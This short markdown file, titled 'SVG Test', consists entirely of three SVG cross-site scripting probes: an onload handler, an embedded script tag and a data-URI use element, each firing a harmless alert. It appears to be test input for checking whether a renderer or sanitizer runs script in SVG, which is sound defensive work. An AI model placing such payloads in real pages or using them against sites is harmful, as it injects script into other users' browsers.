# SVG Test

<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <text x="10" y="30">XSS</text>
</svg>

<svg><script>alert(1)</script></svg>

<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg' onload='alert(1)'></svg>#x" />
